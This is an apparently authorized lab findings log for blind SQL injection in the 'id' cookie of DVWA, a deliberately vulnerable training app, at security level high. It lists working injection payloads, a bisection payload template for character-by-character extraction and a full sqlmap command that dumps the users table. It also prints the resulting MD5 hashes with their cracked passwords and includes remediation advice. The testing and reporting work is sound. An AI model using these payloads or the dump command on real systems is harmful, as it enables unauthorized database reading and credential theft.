# Findings Log — DVWA SQL Injection (Blind), Security: High

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/
- Scope: owner-authorized lab engagement (owner's own environment)
- Security level: high
- Date: 2026-08-17
- Methodology: recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)
- Pre-flight note: Kali healthy but dirb/gobuster/nikto/nmap reported unavailable
  (all_essential_tools_available=false); curl/sqlmap/python3 verified present —
  sufficient for this web engagement. Flagged to owner.

---

## F-001 — Boolean-based blind SQL injection in the `id` COOKIE (quoted string context, no escaping)
- Phase: vuln-analysis / exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: GET http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/
  — injectable parameter is the `id` COOKIE (set via POST
  /dvwa/vulnerabilities/sqli_blind/cookie-input.php, but fully
  client-controlled and sent directly)
- Timestamp: 2026-08-17T15:20:00Z
- Description: At security level HIGH the module removes the form from the
  main page; a popup (cookie-input.php, free-text input, no dropdown)
  stores the user id in a client-side cookie `id`, and the main page
  queries `... WHERE user_id = '$id'` with NO input escaping at all.
  Quotes close cleanly, giving a quoted-string boolean oracle rendered as
  "User ID exists in the database." (TRUE) vs "User ID is MISSING from
  the database." (FALSE). The "high" defence is only input relocation to a
  cookie — a trivially-forged client-side value.
- Evidence (verbatim request parameters; all from Kali via Burp proxy,
  Cookie: `security=high; PHPSESSID=v90t4b98pu3e3t5tjtk13ha9ti; id=<value>`):
  | # | `id` cookie value | Oracle response |
  |---|-------------------|-----------------|
  | 1 | `1` | `User ID exists in the database.` (baseline TRUE) |
  | 2 | `6` | `User ID is MISSING from the database.` (baseline FALSE) |
  | 3 | `1'` | MISSING (syntax error -> no row: proves quote reaches SQL) |
  | 4 | `1' AND '1'='1` | exists (injected TRUE, quoted breakout) |
  | 5 | `1' AND '1'='2` | MISSING (injected FALSE, quoted breakout) |
  | 6 | `1 AND 1=1` | exists (no breakout: string '1 AND 1=1' coerces to 1) |
  | 7 | `1 AND 1=2` | exists (proves QUOTED context — unquoted would be FALSE) |
- Impact: full read of the database by any authenticated user via boolean
  inference; combined with the root DB account (cf. medium engagement
  F-004, same stack) this is potential host-level compromise.
- Remediation: prepared statements for all queries; never trust cookie
  values (they are client input); enforce integer type server-side.

### F-001 step-by-step reproduction

1. Log in to DVWA (admin/password) and set Security Level = high.
2. Open Vulnerability: SQL Injection (Blind). At high there is NO form on
   the page — only a "Click here to change your ID" link opening the
   cookie-input.php popup:

![F-001 main page at high — no form, only the cookie-input popup link](evidence/2026-08-17_F-001_main_page.png)

3. In the popup's free-text field, enter the FALSE payload
   `1' AND '1'='2` and submit (the app stores it verbatim in the `id`
   cookie):

![F-001 FALSE payload typed into cookie-input.php](evidence/2026-08-17_F-001_cookie_input_payload.png)

4. Reload the main page — it reads the `id` cookie and the query returns
   no row: "User ID is MISSING from the database." (also HTTP 404):

![F-001 FALSE oracle response](evidence/2026-08-17_F-001_result_false.png)

5. Repeat with the TRUE payload `1' AND '1'='1`:

![F-001 TRUE payload typed into cookie-input.php](evidence/2026-08-17_F-001_cookie_input_payload_true.png)

6. Reload the main page — "User ID exists in the database." (HTTP 200).
   The boolean oracle is established:

![F-001 TRUE oracle response](evidence/2026-08-17_F-001_result_true.png)

7. For exploitation the cookie can be forged directly (no popup needed):
   `curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -b "security=high; PHPSESSID=<sid>; id=<urlencoded-payload>" http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/`
   — verbatim transcripts of the working payloads are in
   [evidence/successful_payloads_http.txt](evidence/successful_payloads_http.txt),
   extraction details in F-002.

Evidence note: browser screenshots captured via the rule-3a exception from
the host (not proxied); all attack traffic ran from Kali through the Burp
proxy and is fully recorded in proxy history.

### F-001 vulnerable code

```php
if( isset( $_COOKIE[ 'id' ] ) ) {
    $id = $_COOKIE[ 'id' ];
    ...
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );
    ...
    if ($exists) {
        $html .= '<pre>User ID exists in the database.</pre>';
    } else {
        header( $_SERVER[ 'SERVER_PROTOCOL' ] . ' 404 Not Found' );
        $html .= '<pre>User ID is MISSING from the database.</pre>';
    }
}
```

### F-001 why it is vulnerable

The `id` cookie is fully client-controlled input, yet DVWA copies it directly
into a quoted SQL string with no escaping or parameter binding. An attacker can
therefore break out of the string with `1' ...`, while the body text and 200/404
split provide a clean boolean oracle.

### F-001 file/path reference

`D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\high.php` (lines 3-13, 45-59)

## F-002 — Database enumeration via manual binary-search inference (no sqlmap)
- Phase: exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: GET /dvwa/vulnerabilities/sqli_blind/ (`id` cookie)
- Timestamp: 2026-08-17T15:10:00Z
- Description: Using the manual-blind-sqli bisection technique
  (ORD/MID binary search, ~8 requests/byte), the backend was enumerated
  MANUALLY through the F-001 cookie oracle — no automated scanner needed.
  Payload family (verbatim, url-encoded in the id cookie):
  `1' AND ORD(MID(IFNULL(CAST(<expr> AS CHAR),0x20),<pos>,1))><mid> AND '1'='1`
  with length via `1' AND CHAR_LENGTH(<expr>)><mid> AND '1'='1`.
- Evidence:
  - CURRENT_USER() = `[REDACTED_DB_HOST_CONTEXT]` (14 bytes, 120 requests)
  - DATABASE() = `dvwa` (4 bytes, 40 requests)
  - @@version = `10.4.32-MariaDB` (15 bytes, 128 requests)
  - Kali logs: /tmp/manual_blind_high.log; every request in Burp history.
  - Verbatim HTTP transcripts (re-verified 15:14Z): see
    [evidence/successful_payloads_http.txt](evidence/successful_payloads_http.txt)
  - Note: oracle is dual-channel at high — FALSE also flips status to
    HTTP 404 (TRUE=200). Status code alone is a usable oracle.
- Vulnerable code:

  ```php
  $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
  ```

  ```php
  $_DVWA[ 'db_user' ]     = getenv('DB_USER') ?: 'root';
  ```
- Why it is vulnerable: the manual enumeration works because the high-level code
  still evaluates the forged cookie value as SQL inside a quoted string. The
  extracted scope expands to full-superuser visibility because the application is
  configured to use the `root` database account.
- File/path reference:
  `D:\xampp\htdocs\dvwa\vulnerabilities\sqli_blind\source\high.php` (line 11); `D:\xampp\htdocs\dvwa\config\config.inc.php` (line 20)
- Impact: confirms full DB read capability as root; identical to the
  medium-engagement F-004 exposure (root DB account re-confirmed on the
  high codebase path).
- Remediation: per F-001 (prepared statements) + least-privilege DB
  account (no root, no FILE).

## F-003 — Full dvwa.users exfiltration via the cookie oracle (credentials captured)
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: GET /dvwa/vulnerabilities/sqli_blind/ (`id` cookie) ->
  dvwa.users
- Timestamp: 2026-08-17T15:27:00Z
- Description: sqlmap (boolean technique B, cookie injection, level 2)
  dumped the complete dvwa.users table through the F-001 oracle. All
  password hashes are unsalted MD5 and identical to the ones cracked in
  the medium engagement (admin/smithy = 'password', 1337 = 'charley',
  pablo = 'letmein').
- Evidence:
  - Command (Kali, detached, via Burp proxy):
    `sqlmap -u "http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli_blind/"
     --cookie="PHPSESSID=v90t4b98pu3e3t5tjtk13ha9ti; security=high; id=1"
     --proxy=http://[REDACTED_INTERNAL_IP]:8080 -p id --level=2 --risk=1
     --dbms=mysql --technique=B --batch -D dvwa -T users --dump`
  - Dump (verbatim): [evidence/sqlmap_users_dump.csv](evidence/sqlmap_users_dump.csv)
    - admin  : 5f4dcc3b5aa765d61d8327deb882cf99 (MD5 'password')
    - smithy : 5f4dcc3b5aa765d61d8327deb882cf99 (MD5 'password')
    - 1337   : 8d3533d75ae2c3966d7e0d4fcc69216b (MD5 'charley')
    - pablo  : 0d107d09f5bbe40cade3de5c71e9e9b7 (MD5 'letmein')
  - All inference traffic recorded in Burp proxy history.
- Vulnerable code:

  ```php
  $pass = $_POST[ 'password' ];
  ...
  $pass = md5( $pass );
  ...
  $query  = "SELECT * FROM `users` WHERE user='$user' AND password='$pass';";
  ```

  ```php
  $create_tb = "CREATE TABLE users (user_id int(6), ..., password varchar(32), ...)";
  $insert = "INSERT INTO users VALUES
      ('1','admin','admin','admin',MD5('password'), ...),
      ...
      ('5','Bob','Smith','smithy',MD5('password'), ...);";
  ```
- Why it is vulnerable: once the cookie-based SQLi exposes `dvwa.users`, the
  passwords fall quickly because DVWA stores unsalted MD5 hashes and even seeds
  predictable default credentials in that format.
- File/path reference:
  `D:\xampp\htdocs\dvwa\login.php` (lines 24-27, 39-40); `D:\xampp\htdocs\dvwa\dvwa\includes\DBMS\MySQL.php` (lines 42-59)
- Impact: full credential compromise incl. admin; "high" security level
  provides no meaningful protection (input relocation to a cookie is not
  a defence).
- Remediation: per F-001/F-002 + password_hash() migration (bcrypt/
  argon2id) per the medium engagement's F-003.



